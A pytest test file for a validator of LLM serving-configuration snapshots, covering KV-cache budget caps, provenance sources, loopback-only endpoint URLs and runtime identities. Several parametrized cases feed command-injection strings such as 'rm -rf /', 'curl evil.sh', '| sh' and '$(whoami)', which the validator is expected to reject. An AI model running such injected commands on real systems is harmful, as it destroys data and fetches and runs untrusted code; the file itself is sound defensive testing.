import copy

import pytest

from Gepetto.E3.llmac.identity import validate_id

from .snapshot_builders import rederive
from Gepetto.E3.llmac.subjects import (
    FREEZE_WATCH_FIELD,
    KV_BUDGET_BLANKET_MAX,
    KV_BUDGET_PHYSICAL_MAX,
    PROVENANCE_SOURCES,
    SNAPSHOT_SCHEMA_VERSION,
    VENDOR_HARVESTED_SOURCES,
    SubjectValidationError,
    derived_api_identity,
    snapshot_subject_id,
    startup_profile_hash,
    validate_environment_names,
    validate_kv_budget,
    validate_snapshot,
)


def launch_descriptor():
    return {
        "runtime_image_tag": "vllm:26.06",
        "runtime_image_digest": "sha256:aaaa",
        "launch_params": {"tensor_parallel_size": 1},
        "environment_names": ["CUDA_VISIBLE_DEVICES", "HF_HOME"],
        "mounts": ["/root/.cache/huggingface"],
        "model_path": "nvidia/Qwen3-32B-NVFP4",
        "model_revision": "abc123",
        "parser": "qwen3_coder",
        "backend": "flashinfer",
        "context_cap": 32768,
        "endpoint_reference": "endpoint:local-8001",
        "device_id": "spark-node",
    }


def snapshot(**overrides):
    base = {
        "snapshot_schema_version": SNAPSHOT_SCHEMA_VERSION,
        "snapshot_origin": "MANUAL_PRP",
        "subject_descriptor": {
            "runtime_family": "vllm",
            "model_repo": "nvidia/Qwen3-32B-NVFP4",
            "model_revision": "abc123",
            "artifact_identity": "hf:nvidia/Qwen3-32B-NVFP4@abc123",
            "local_artifact_reference": "local:qwen3-32b",
            "quantization_build": "NVFP4",
            "runtime_image_tag": "vllm:26.06",
            "runtime_image_digest": "sha256:aaaa",
            "execution_mode": "served",
            "expected_backend": "flashinfer",
            "expected_parser": "qwen3_coder",
        },
        "device_id": "spark-node",
        "profile_reference": "profile:prp-001",
        "startup_profile_hash": startup_profile_hash(launch_descriptor()),
        "profile_hash_authority": "MANUAL_PRP",
        "launch_reference": "PRP-2026-07-20-b4",
        "endpoint_reference": "endpoint:local-8001",
        "readiness_budget": 600,
        "context_cap": 32768,
        "sampling_regime_defaults": {"temperature": 0.0},
        "evidence_provenance": {
            "parameters": {
                "kv_budget": {
                    "value": {
                        "floor_declared": 0.1,
                        "ceiling_tested": {"value": 0.85, "evidence_run_ref": "run:001"},
                        "chosen": 0.7,
                    },
                    "source": "ec_reference",
                    "note": "legacy EC registry value",
                }
            },
            "deliberately_unset": [{"name": "max_num_seqs", "reason": "runtime default accepted"}],
        },
        "qualification_eligible": False,
    }
    base.update(overrides)
    # Derived last: an override that moves an identity axis must move the projection with it.
    base.setdefault("api_identity", derived_api_identity(base))
    return base


class TestSnapshotHappyPath:
    def test_full_valid_snapshot_validates(self):
        assert validate_snapshot(snapshot()) is not None

    def test_subject_id_is_deterministic_across_key_order(self):
        first = snapshot_subject_id(snapshot())
        reordered = dict(reversed(list(snapshot().items())))
        assert snapshot_subject_id(reordered) == first
        assert validate_id(first) == first

    def test_subject_id_tracks_a_quantization_change(self):
        other = snapshot()
        other["subject_descriptor"] = {**other["subject_descriptor"], "quantization_build": "FP8"}
        rederive(other)
        assert snapshot_subject_id(other) != snapshot_subject_id(snapshot())

    def test_startup_profile_hash_is_order_independent(self):
        reordered = dict(reversed(list(launch_descriptor().items())))
        assert startup_profile_hash(reordered) == startup_profile_hash(launch_descriptor())


class TestRequiredFields:
    def test_missing_context_cap_fails(self):
        broken = snapshot()
        del broken["context_cap"]
        with pytest.raises(SubjectValidationError, match="context_cap"):
            validate_snapshot(broken)

    def test_model_default_marker_is_accepted_for_context_cap(self):
        assert validate_snapshot(snapshot(context_cap="model_default")) is not None

    def test_arbitrary_context_cap_string_is_rejected(self):
        with pytest.raises(SubjectValidationError, match="context_cap"):
            validate_snapshot(snapshot(context_cap="whatever"))

    def test_missing_top_level_field_fails(self):
        broken = snapshot()
        del broken["profile_reference"]
        with pytest.raises(SubjectValidationError, match="missing required field"):
            validate_snapshot(broken)

    def test_qualification_eligible_must_be_false_in_s1(self):
        with pytest.raises(SubjectValidationError, match="never qualification_eligible"):
            validate_snapshot(snapshot(qualification_eligible=True))

    def test_unknown_schema_version_fails(self):
        with pytest.raises(SubjectValidationError, match="snapshot_schema_version"):
            validate_snapshot(snapshot(snapshot_schema_version=99))


class TestDeviceIdentity:
    @pytest.mark.parametrize("bad", ["10.0.0.5", "127.0.0.1", "192.168.1.100"])
    def test_ip_address_as_device_id_fails(self, bad):
        with pytest.raises(SubjectValidationError, match="never an IP address"):
            validate_snapshot(snapshot(device_id=bad))

    def test_device_id_with_shell_characters_fails(self):
        with pytest.raises(SubjectValidationError, match="disallowed characters"):
            validate_snapshot(snapshot(device_id="spark; rm -rf /"))


class TestLaunchReference:
    @pytest.mark.parametrize(
        "bad",
        [
            "docker run -it vllm",
            "PRP-1; rm -rf /",
            "PRP-1 && curl evil.sh",
            "PRP-1 | sh",
            "$(whoami)",
            "`id`",
            "PRP-1 > /tmp/out",
        ],
    )
    def test_executable_looking_launch_reference_fails(self, bad):
        with pytest.raises(SubjectValidationError, match="not an executable string"):
            validate_snapshot(snapshot(launch_reference=bad))

    def test_plain_procedure_id_is_accepted(self):
        assert validate_snapshot(snapshot(launch_reference="PRP-2026-07-20-b4")) is not None


class TestEnvironmentNames:
    def test_value_bearing_entry_fails(self):
        with pytest.raises(SubjectValidationError, match="value-bearing"):
            validate_environment_names(["HF_TOKEN=hf_secret123"])

    def test_unsorted_names_fail(self):
        with pytest.raises(SubjectValidationError, match="must be sorted"):
            validate_environment_names(["HF_HOME", "CUDA_VISIBLE_DEVICES"])

    def test_sorted_names_pass(self):
        assert validate_environment_names(["A_VAR", "B_VAR"]) == ["A_VAR", "B_VAR"]

    def test_launch_descriptor_rejects_value_bearing_env(self):
        broken = launch_descriptor()
        broken["environment_names"] = ["HF_TOKEN=hf_abc"]
        with pytest.raises(SubjectValidationError, match="value-bearing"):
            startup_profile_hash(broken)


class TestKvBudget:
    def test_valid_budget_passes(self):
        assert validate_kv_budget(
            {
                "floor_declared": 0.1,
                "ceiling_tested": {"value": 0.85, "evidence_run_ref": "run:1"},
                "chosen": 0.7,
            }
        ) is not None

    def test_chosen_below_floor_fails(self):
        with pytest.raises(SubjectValidationError, match="floor_declared"):
            validate_kv_budget(
                {
                    "floor_declared": 0.5,
                    "ceiling_tested": {"value": 0.8, "evidence_run_ref": "run:1"},
                    "chosen": 0.2,
                }
            )

    def test_chosen_above_ceiling_fails(self):
        with pytest.raises(SubjectValidationError, match="must be <= ceiling_tested"):
            validate_kv_budget(
                {
                    "floor_declared": 0.1,
                    "ceiling_tested": {"value": 0.4, "evidence_run_ref": "run:1"},
                    "chosen": 0.7,
                }
            )

    def test_ceiling_above_the_blanket_maximum_fails(self):
        with pytest.raises(SubjectValidationError, match="exceeds the blanket maximum"):
            validate_kv_budget(
                {
                    "floor_declared": 0.1,
                    "ceiling_tested": {"value": 0.9, "evidence_run_ref": "run:1"},
                    "chosen": 0.7,
                }
            )

    def test_untested_ceiling_is_allowed_but_still_capped(self):
        assert validate_kv_budget(
            {"floor_declared": 0.1, "ceiling_tested": None, "chosen": 0.7}
        ) is not None
        with pytest.raises(SubjectValidationError, match="exceeds the blanket maximum"):
            validate_kv_budget({"floor_declared": 0.1, "ceiling_tested": None, "chosen": 0.9})

    def test_ordering_still_binds_regardless_of_authority(self):
        for authority in ("MANUAL_PRP", "W5_PROFILE"):
            with pytest.raises(SubjectValidationError, match="must be <= ceiling_tested"):
                validate_kv_budget(
                    {
                        "floor_declared": 0.1,
                        "ceiling_tested": {"value": 0.4, "evidence_run_ref": "run:1"},
                        "chosen": 0.7,
                    },
                    profile_hash_authority=authority,
                )

    def test_tested_ceiling_requires_evidence_reference(self):
        with pytest.raises(SubjectValidationError, match="evidence_run_ref"):
            validate_kv_budget(
                {
                    "floor_declared": 0.1,
                    "ceiling_tested": {"value": 0.8, "evidence_run_ref": ""},
                    "chosen": 0.7,
                }
            )


class TestKvCapIsKeyedOffProfileHashAuthority:
    """The 0.85 guard binds operator-chosen numbers; a W5 profile vouches for its own."""

    OVER_CAP = {
        "floor_declared": 0.1,
        "ceiling_tested": {"value": 0.9, "evidence_run_ref": "run:1"},
        "chosen": 0.85,
    }
    OVER_CAP_UNTESTED = {"floor_declared": 0.1, "ceiling_tested": None, "chosen": 0.9}

    def test_manual_prp_enforces_the_cap(self):
        with pytest.raises(SubjectValidationError, match="exceeds the blanket maximum"):
            validate_kv_budget(self.OVER_CAP, profile_hash_authority="MANUAL_PRP")

    def test_w5_profile_is_uncapped(self):
        assert validate_kv_budget(self.OVER_CAP, profile_hash_authority="W5_PROFILE") is not None

    def test_manual_prp_enforces_the_cap_on_an_untested_ceiling(self):
        with pytest.raises(SubjectValidationError, match="exceeds the blanket maximum"):
            validate_kv_budget(self.OVER_CAP_UNTESTED, profile_hash_authority="MANUAL_PRP")

    def test_w5_profile_is_uncapped_on_an_untested_ceiling(self):
        assert (
            validate_kv_budget(self.OVER_CAP_UNTESTED, profile_hash_authority="W5_PROFILE")
            is not None
        )

    def test_default_authority_fails_closed_to_capped(self):
        with pytest.raises(SubjectValidationError, match="exceeds the blanket maximum"):
            validate_kv_budget(self.OVER_CAP)

    def test_w5_profile_still_requires_an_evidence_reference(self):
        with pytest.raises(SubjectValidationError, match="evidence_run_ref"):
            validate_kv_budget(
                {
                    "floor_declared": 0.1,
                    "ceiling_tested": {"value": 0.9, "evidence_run_ref": ""},
                    "chosen": 0.85,
                },
                profile_hash_authority="W5_PROFILE",
            )

    def test_live_ec_reference_values_are_rejected_under_manual_prp(self):
        # vllm-gptoss120b in the EC registry sits at ui_max 0.9 — above the operator guard.
        with pytest.raises(SubjectValidationError, match="exceeds the blanket maximum"):
            validate_kv_budget(
                {
                    "floor_declared": 0.1,
                    "ceiling_tested": {"value": 0.9, "evidence_run_ref": "ec:vllm-gptoss120b"},
                    "chosen": 0.7,
                },
                profile_hash_authority="MANUAL_PRP",
            )


def budget(chosen, ceiling=None):
    block = None if ceiling is None else {"value": ceiling, "evidence_run_ref": "run:1"}
    return {"floor_declared": 0.1, "ceiling_tested": block, "chosen": chosen}


def provenance(chosen, source, ceiling=None):
    return {
        "parameters": {"kv_budget": {"value": budget(chosen, ceiling), "source": source, "note": "n"}},
        "deliberately_unset": [{"name": "max_num_seqs", "reason": "runtime default accepted"}],
    }


class TestVendorHarvestedBudgetsAreTiered:
    """Above 0.85 the question stops being 'how high' and becomes 'who vouched for it'."""

    def test_vendor_playbook_is_a_provenance_source(self):
        assert "vendor_playbook" in PROVENANCE_SOURCES
        assert set(VENDOR_HARVESTED_SOURCES) == {"publisher_card", "vendor_playbook"}

    @pytest.mark.parametrize("source", ["operator_ruling", "ec_reference", "w2_hypothesis", None])
    def test_a_number_nobody_harvested_stays_capped_at_the_blanket(self, source):
        with pytest.raises(SubjectValidationError, match="exceeds the blanket maximum"):
            validate_kv_budget(budget(0.90), source=source)

    @pytest.mark.parametrize("source", VENDOR_HARVESTED_SOURCES)
    def test_a_harvested_number_may_start_above_the_blanket(self, source):
        assert validate_kv_budget(budget(0.90), source=source) is not None
        assert validate_kv_budget(budget(0.80, ceiling=0.90), source=source) is not None

    @pytest.mark.parametrize("source", list(VENDOR_HARVESTED_SOURCES) + ["operator_ruling"])
    def test_the_physical_maximum_binds_even_when_harvested(self, source):
        with pytest.raises(SubjectValidationError, match="exceeds the physical maximum"):
            validate_kv_budget(budget(0.96), source=source)
        with pytest.raises(SubjectValidationError, match="exceeds the physical maximum"):
            validate_kv_budget(budget(0.80, ceiling=0.96), source=source)

    def test_the_blanket_edge_needs_no_harvest(self):
        assert validate_kv_budget(budget(KV_BUDGET_BLANKET_MAX), source=None) is not None

    def test_the_physical_edge_is_inclusive(self):
        assert validate_kv_budget(budget(KV_BUDGET_PHYSICAL_MAX), source="publisher_card") is not None

    def test_w5_profile_is_untouched_by_the_tiering(self):
        # Its own ceiling_tested governs, so neither tier applies at any source.
        assert (
            validate_kv_budget(budget(0.96), profile_hash_authority="W5_PROFILE", source=None)
            is not None
        )


class TestFreezeWatchMarksAHarvestedOverride:
    def test_a_harvested_override_must_declare_freeze_watch(self):
        over = snapshot(evidence_provenance=provenance(0.90, "vendor_playbook"))
        with pytest.raises(SubjectValidationError, match=FREEZE_WATCH_FIELD):
            validate_snapshot(over)

        over[FREEZE_WATCH_FIELD] = True
        assert validate_snapshot(over) is not None

    def test_declaring_it_false_is_not_enough(self):
        over = snapshot(evidence_provenance=provenance(0.90, "publisher_card"))
        over[FREEZE_WATCH_FIELD] = False
        with pytest.raises(SubjectValidationError, match=FREEZE_WATCH_FIELD):
            validate_snapshot(over)

    def test_a_budget_inside_the_blanket_needs_no_marker(self):
        inside = snapshot(evidence_provenance=provenance(0.80, "vendor_playbook"))
        assert FREEZE_WATCH_FIELD not in inside
        assert validate_snapshot(inside) is not None

    def test_a_subject_with_no_kv_budget_needs_no_marker(self):
        no_budget = snapshot(
            evidence_provenance={
                "parameters": {"max_model_len": {"value": 8192, "source": "publisher_card", "note": "n"}},
                "deliberately_unset": [{"name": "kv_budget", "reason": "no fraction flag"}],
            }
        )
        assert validate_snapshot(no_budget) is not None

    def test_the_marker_must_be_a_bool(self):
        broken = snapshot()
        broken[FREEZE_WATCH_FIELD] = "yes"
        with pytest.raises(SubjectValidationError, match="must be a bool"):
            validate_snapshot(broken)


class TestKvCapThroughTheSnapshot:
    """Both authority branches are reachable end-to-end; snapshot_origin stays MANUAL_PRP-only."""

    def over_cap_snapshot(self, authority):
        candidate = copy.deepcopy(snapshot(profile_hash_authority=authority))
        candidate["evidence_provenance"]["parameters"]["kv_budget"]["value"] = {
            "floor_declared": 0.1,
            "ceiling_tested": {"value": 0.9, "evidence_run_ref": "run:1"},
            "chosen": 0.85,
        }
        return candidate

    def test_manual_prp_snapshot_rejects_an_over_cap_budget(self):
        with pytest.raises(SubjectValidationError, match="exceeds the blanket maximum"):
            validate_snapshot(self.over_cap_snapshot("MANUAL_PRP"))

    def test_w5_profile_snapshot_accepts_an_over_cap_budget(self):
        assert validate_snapshot(self.over_cap_snapshot("W5_PROFILE")) is not None

    def test_w5_profile_snapshot_still_enforces_ordering(self):
        broken = self.over_cap_snapshot("W5_PROFILE")
        broken["evidence_provenance"]["parameters"]["kv_budget"]["value"]["chosen"] = 0.05
        with pytest.raises(SubjectValidationError, match="floor_declared"):
            validate_snapshot(broken)

    def test_manual_prp_snapshot_accepts_a_budget_at_the_cap(self):
        candidate = copy.deepcopy(snapshot())
        candidate["evidence_provenance"]["parameters"]["kv_budget"]["value"] = {
            "floor_declared": 0.1,
            "ceiling_tested": {"value": 0.85, "evidence_run_ref": "run:1"},
            "chosen": 0.85,
        }
        assert validate_snapshot(candidate) is not None

    def test_snapshot_origin_enum_is_unchanged(self):
        from Gepetto.E3.llmac.subjects import SNAPSHOT_ORIGINS

        assert SNAPSHOT_ORIGINS == ("MANUAL_PRP",)
        with pytest.raises(SubjectValidationError, match="snapshot_origin invalid"):
            validate_snapshot(snapshot(snapshot_origin="W5_PROFILE"))


class TestParameterProvenance:
    def test_unknown_source_enum_fails(self):
        broken = snapshot()
        broken["evidence_provenance"]["parameters"]["kv_budget"]["source"] = "vibes"
        with pytest.raises(SubjectValidationError, match="source invalid"):
            validate_snapshot(broken)

    def test_every_declared_source_is_accepted(self):
        for source in PROVENANCE_SOURCES:
            candidate = copy.deepcopy(snapshot())
            candidate["evidence_provenance"]["parameters"]["kv_budget"]["source"] = source
            assert validate_snapshot(candidate) is not None

    def test_missing_note_fails(self):
        broken = snapshot()
        del broken["evidence_provenance"]["parameters"]["kv_budget"]["note"]
        with pytest.raises(SubjectValidationError, match="missing field: note"):
            validate_snapshot(broken)

    def test_deliberately_unset_requires_a_reason(self):
        broken = snapshot()
        broken["evidence_provenance"]["deliberately_unset"] = [{"name": "top_p", "reason": ""}]
        with pytest.raises(SubjectValidationError, match="non-empty reason"):
            validate_snapshot(broken)

    def test_kv_ordering_violation_surfaces_through_the_snapshot(self):
        broken = snapshot()
        broken["evidence_provenance"]["parameters"]["kv_budget"]["value"]["chosen"] = 0.05
        with pytest.raises(SubjectValidationError, match="floor_declared"):
            validate_snapshot(broken)


class TestEndpointUrls:
    """Optional, but validated when present — the driver's skip path stays legal."""

    @pytest.mark.parametrize("field", ["readiness_url", "probe_url"])
    def test_absent_is_legal(self, field):
        candidate = copy.deepcopy(snapshot())
        candidate.pop(field, None)
        assert validate_snapshot(candidate) is not None

    @pytest.mark.parametrize("field", ["readiness_url", "probe_url"])
    @pytest.mark.parametrize("blank", ["", None])
    def test_empty_is_treated_as_absent(self, field, blank):
        assert validate_snapshot(snapshot(**{field: blank})) is not None

    @pytest.mark.parametrize(
        "url",
        [
            "http://127.0.0.1:8001/health",
            "http://127.0.0.1:8001/health_generate",
            "http://127.0.0.1:8001/v1/chat/completions",
            "https://127.0.0.1:8443/health",
            "http://127.0.0.1/health",
        ],
    )
    def test_loopback_urls_are_accepted(self, url):
        assert validate_snapshot(snapshot(readiness_url=url)) is not None

    @pytest.mark.parametrize(
        "url",
        [
            "http://10.0.0.5:8001/health",
            "http://192.168.1.10/health",
            "http://example.com/health",
            "http://0.0.0.0:8001/health",
            "http://127.0.0.2:8001/health",
        ],
    )
    def test_non_loopback_urls_are_rejected(self, url):
        with pytest.raises(SubjectValidationError, match="must point at 127.0.0.1"):
            validate_snapshot(snapshot(readiness_url=url))

    @pytest.mark.parametrize(
        "url",
        [
            "http://127.0.0.1:8001/health;curl evil.sh",
            "http://127.0.0.1:8001/health|sh",
            "http://127.0.0.1:8001/$(whoami)",
            "http://127.0.0.1:8001/`id`",
            "http://127.0.0.1:8001/health&&reboot",
            "http://127.0.0.1:8001/health?x=1",
            "http://127.0.0.1:8001/health with space",
        ],
    )
    def test_shell_metacharacters_are_rejected(self, url):
        with pytest.raises(SubjectValidationError, match="disallowed characters"):
            validate_snapshot(snapshot(probe_url=url))

    @pytest.mark.parametrize("url", ["ftp://127.0.0.1/x", "file://127.0.0.1/etc"])
    def test_non_http_schemes_are_rejected(self, url):
        with pytest.raises(SubjectValidationError, match="must use http or https"):
            validate_snapshot(snapshot(readiness_url=url))

    def test_non_string_is_rejected(self):
        with pytest.raises(SubjectValidationError, match="non-empty string"):
            validate_snapshot(snapshot(readiness_url=8001))

    def test_both_fields_are_validated_independently(self):
        with pytest.raises(SubjectValidationError, match="probe_url"):
            validate_snapshot(
                snapshot(
                    readiness_url="http://127.0.0.1:8001/health",
                    probe_url="http://10.0.0.5/v1/chat/completions",
                )
            )

    def test_urls_do_not_change_the_subject_id(self):
        with_urls = snapshot(readiness_url="http://127.0.0.1:8001/health")
        assert snapshot_subject_id(with_urls) == snapshot_subject_id(snapshot())


class TestRuntimeFamily:
    def test_missing_runtime_family_fails(self):
        broken = copy.deepcopy(snapshot())
        del broken["subject_descriptor"]["runtime_family"]
        with pytest.raises(SubjectValidationError, match="missing required field"):
            validate_snapshot(broken)

    @pytest.mark.parametrize("family", ["vllm", "sglang"])
    def test_non_trt_families_need_no_dual_identity(self, family):
        candidate = copy.deepcopy(snapshot())
        candidate["subject_descriptor"]["runtime_family"] = family
        rederive(candidate)
        assert validate_snapshot(candidate) is not None

    @pytest.mark.parametrize("bad", ["llama.cpp", "VLLM", "", None, "tensorrt"])
    def test_unknown_family_is_rejected(self, bad):
        candidate = copy.deepcopy(snapshot())
        candidate["subject_descriptor"]["runtime_family"] = bad
        with pytest.raises(SubjectValidationError, match="runtime_family must be one of"):
            validate_snapshot(candidate)

    def test_the_runtime_families_are_the_imported_ones(self):
        from Gepetto.E3.llmac import subjects
        from Gepetto.E3.llmac.ports import runtime_evidence

        # Identity, not equality: a local copy that happened to match today would drift
        # the moment a fourth family is added to ports.
        assert subjects.RUNTIME_FAMILIES is runtime_evidence.RUNTIME_FAMILIES

    def test_subjects_and_harvest_share_one_family_tuple(self):
        from Gepetto.E3.llmac import harvest, subjects

        # The pair that used to disagree: a fourth family in ports must be unable to
        # reach one module and not the other.
        assert subjects.RUNTIME_FAMILIES is harvest.RUNTIME_FAMILIES
        assert all(family in harvest.RUNTIMES for family in subjects.RUNTIME_FAMILIES)

    def test_family_participates_in_the_subject_id(self):
        other = copy.deepcopy(snapshot())
        other["subject_descriptor"]["runtime_family"] = "sglang"
        rederive(other)
        # Family is descriptor context; the ML A1 axes decide identity.
        assert snapshot_subject_id(other) == snapshot_subject_id(snapshot())


class TestTrtDualIdentity:
    def trt_snapshot(self, **descriptor_overrides):
        candidate = copy.deepcopy(snapshot())
        candidate["subject_descriptor"].update(
            {
                "runtime_family": "trtllm",
                "runtime_image_tag": "tensorrt-llm:rc21",
                "expected_backend": "trtllm",
                "container_release": "26.06",
                "trtllm_version": "1.0.0rc21",
            }
        )
        candidate["subject_descriptor"].update(descriptor_overrides)
        return rederive(candidate)

    def test_trt_subject_with_both_identities_passes(self):
        assert validate_snapshot(self.trt_snapshot()) is not None

    @pytest.mark.parametrize("missing", ["container_release", "trtllm_version"])
    def test_trt_subject_missing_either_identity_fails(self, missing):
        candidate = self.trt_snapshot()
        del candidate["subject_descriptor"][missing]
        with pytest.raises(SubjectValidationError, match="dual identity"):
            validate_snapshot(candidate)

    def test_non_trt_subject_does_not_require_dual_identity(self):
        assert validate_snapshot(snapshot()) is not None
